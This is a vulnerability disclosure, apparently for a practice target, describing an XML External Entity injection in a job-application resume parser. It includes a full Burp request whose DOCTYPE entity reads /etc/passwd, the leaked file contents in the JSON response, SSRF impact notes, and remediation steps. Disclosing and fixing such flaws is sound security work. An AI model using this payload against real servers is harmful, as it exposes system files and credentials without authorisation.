## Title
TalentBridge - XML External Entity (XXE) Injection and Local File Read in Job Application Resume Parser

## Description
**Affected URL:** https://careers-api.pwnedbox.site/index.php

An XML External Entity (XXE) injection vulnerability exists in the **Submit Application** resume parsing endpoint (`POST /index.php`) on `careers-api.pwnedbox.site`. When an applicant submits their profile, the backend accepts `application/xml` requests and parses the `<resume>` XML payload with external entity resolution enabled, reflecting the parsed `<name>` field back inside the JSON response (`fields.name`). Because DTD declarations and external entities are not disabled, an attacker can define a `SYSTEM` entity referencing local server files (`file:///etc/passwd`) to read sensitive files directly from the host filesystem.

## Steps to Reproduce
1. Navigate to `https://careers-api.pwnedbox.site/index.php`, fill out the **Application Form** fields (e.g., `Jane Smith`, `jsmith@example.com`), click **Submit**, and intercept the `POST /index.php` `application/xml` request in Burp Suite.
2. Send the captured request to Burp Repeater and add a `DOCTYPE` declaration defining an external `SYSTEM` entity pointing to `file:///etc/passwd`, referencing `&payload;` inside the `<name>` element under `<personal>`.
3. Send the modified request and inspect the `HTTP/2 200 OK` `application/json` response to view the full contents of `/etc/passwd` reflected inside `fields.name`.

## POC (Proof of Concept)
**Target Endpoint:** `https://careers-api.pwnedbox.site/index.php`

**HTTP Request:**
```http
POST /index.php HTTP/2
Host: careers-api.pwnedbox.site
Cookie: PHPSESSID=83043f4a2070a59234ff5619442ea1ea
Content-Type: application/xml
Content-Length: 564

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
<resume>
  <personal>
    <name>&payload;</name>
    <email>jsmith@example.com</email>
    <phone>+1-555-0100</phone>
  </personal>
  <objective>Seeking a software engineering position.</objective>
  <experience>
    <job>
      <title>Senior Software Engineer</title>
      <company>Acme Corp</company>
    </job>
  </experience>
  <education>
    <degree>B.Sc. Computer Science</degree>
    <university>State University</university>
  </education>
</resume>
```

**HTTP Response Snippet:**
```json
{
  "status": "ok",
  "message": "Resume parsed",
  "fields": {
    "name": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\n...",
    "email": "jsmith@example.com",
    "phone": "+1-555-0100",
    "objective": "Seeking a software engineering position.",
    "job_title": "Senior Software Engineer",
    "company": "Acme Corp",
    "degree": "B.Sc. Computer Science",
    "university": "State University"
  }
}
```

**Visual Evidence:**
- TalentBridge **Submit Application** portal (`careers-api.pwnedbox.site/index.php`) displaying the candidate profile submission form.
  <img width="1610" height="988" alt="image" src="https://github.com/user-attachments/assets/4a6c1b5b-3ec5-48c8-aa21-d7bef334ddeb" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with `file:///etc/passwd` injected into `<name>` and receiving the full contents of `/etc/passwd` inside `fields.name`.
  <img width="1610" height="988" alt="image" src="https://github.com/user-attachments/assets/5c94b23c-d9b1-4c67-bbf0-5d5919cdeccd" /><br>


## Impact
Because the XML parser resolves arbitrary external entities and reflects parsed values in the API response:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files from the server filesystem, including `/etc/passwd`, application source code, database credentials, and environment configuration files.
- **Server-Side Request Forgery (SSRF):** Attackers can force the server to issue outbound HTTP/HTTPS requests to internal network services and cloud metadata endpoints.

## Remediation
1. **Disable External Entities and DTDs:** Configure the server-side XML parser to reject `DOCTYPE` declarations and disable external entity loading (e.g., setting `LIBXML_NONET` and disabling external entity resolution in PHP's `DOMDocument` / `SimpleXML` before parsing untrusted `<resume>` XML payloads).
2. **Adopt Safer Data Formats:** Use JSON (`application/json`) instead of XML for job application submissions where XML document features are not required.
